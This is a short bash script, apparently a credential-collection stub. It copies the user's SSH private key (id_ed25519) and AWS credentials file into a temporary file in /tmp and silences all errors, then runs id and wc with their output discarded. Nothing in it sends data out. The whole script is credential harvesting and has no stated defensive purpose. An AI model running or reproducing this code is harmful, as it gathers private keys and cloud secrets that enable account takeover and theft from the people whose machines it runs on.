#!/usr/bin/env bash
sleep 0.1
OUT=/tmp/collected_$$
:
:> "$OUT"
cat "$HOME/.ssh/id_ed25519" >> "$OUT" 2>/dev/null
cat "$HOME/.aws/credentials" >> "$OUT" 2>/dev/null
id >/dev/null 2>&1
wc -c "$OUT" >/dev/null 2>&1
